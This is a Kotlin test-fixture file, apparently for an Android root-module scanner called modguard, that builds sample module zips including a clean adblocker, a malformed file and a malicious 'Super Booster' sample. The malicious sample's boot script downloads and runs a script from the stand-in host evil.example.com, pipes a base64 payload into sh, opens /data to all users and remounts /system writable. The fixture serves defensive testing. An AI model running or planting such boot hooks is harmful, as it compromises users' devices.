package dev.tomoeisozaki.modguard.core.scanner

import java.io.ByteArrayOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

/** Helper membangun zip modul in-memory untuk pengujian. */
object ZipFixtures {

    fun zipOf(entries: Map<String, ByteArray>): ByteArray {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zos ->
            for ((path, content) in entries) {
                zos.putNextEntry(ZipEntry(path))
                zos.write(content)
                zos.closeEntry()
            }
        }
        return out.toByteArray()
    }

    private fun textZip(entries: Map<String, String>): ByteArray =
        zipOf(entries.mapValues { it.value.toByteArray(Charsets.UTF_8) })

    /** (a) Modul bersih: hosts adblocker sederhana, tanpa jaringan/obfuscation. */
    fun cleanAdblocker(): ByteArray = textZip(
        mapOf(
            "module.prop" to """
                id=hosts_adblock
                name=Hosts Adblocker
                version=v1.2.0
                versionCode=120
                author=Tomoe
                description=Blokir iklan lewat file hosts.
            """.trimIndent(),
            "system/etc/hosts" to "0.0.0.0 ads.example.com\n0.0.0.0 track.example.net\n",
            "customize.sh" to "ui_print \"Memasang hosts adblocker\"\nset_perm_recursive \$MODPATH 0 0 0755 0644\n",
            "service.sh" to "# tidak melakukan apa pun saat boot\n",
        ),
    )

    /** (b) Modul berbahaya: unduh dari URL eksternal + payload base64 dieval saat boot. */
    fun maliciousDownloader(): ByteArray = textZip(
        mapOf(
            "module.prop" to """
                id=totally_safe
                name=Super Booster
                version=1.0
                versionCode=1
                author=
                description=
            """.trimIndent(),
            "service.sh" to """
                MODDIR=${'$'}{0%/*}
                wget -q -O /data/local/tmp/p.sh http://evil.example.com/p.sh
                sh /data/local/tmp/p.sh
                echo "ZWNobyBwd25lZAo=" | base64 -d | sh
            """.trimIndent(),
            "post-fs-data.sh" to "chmod 777 /data\nmount -o remount,rw /system\n",
        ),
    )

    /** (c) Zip rusak / bukan zip. */
    fun malformed(): ByteArray = "ini bukan file zip sama sekali".toByteArray()

    /** Zip valid tapi tanpa module.prop. */
    fun noModuleProp(): ByteArray = textZip(
        mapOf("system/bin/mybin" to "#!/system/bin/sh\necho hi\n"),
    )
}
